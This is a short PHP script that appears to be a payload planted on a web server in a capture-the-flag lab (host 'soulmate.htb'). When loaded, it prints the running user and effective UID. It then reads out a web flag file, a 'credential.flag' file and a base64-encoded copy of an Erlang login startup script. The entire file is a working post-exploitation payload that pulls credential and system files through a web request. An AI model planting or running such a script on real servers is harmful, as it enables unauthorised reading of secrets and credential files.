<?php
declare(strict_types=1);
header('Content-Type: text/plain; charset=utf-8');

$euid = function_exists('posix_geteuid') ? posix_geteuid() : -1;
$account = $euid >= 0 && function_exists('posix_getpwuid')
    ? (posix_getpwuid($euid)['name'] ?? 'unknown')
    : 'unknown';

$webPath = '/var/www/soulmate.htb/data/web.txt';
$credentialPath = '/usr/local/lib/erlang_login/credential.flag';
$startupPath = '/usr/local/lib/erlang_login/start.escript';

foreach ([$webPath, $credentialPath, $startupPath] as $path) {
    if (!is_readable($path)) {
        http_response_code(500);
        echo "READ_ERROR=" . $path . "\n";
        exit;
    }
}

echo "USER=" . $account . "\n";
echo "EUID=" . $euid . "\n";
echo "WEB_FLAG=" . trim((string) file_get_contents($webPath)) . "\n";
echo "CREDENTIAL_FLAG=" . trim((string) file_get_contents($credentialPath)) . "\n";
echo "START_SCRIPT_B64=" . base64_encode((string) file_get_contents($startupPath)) . "\n";
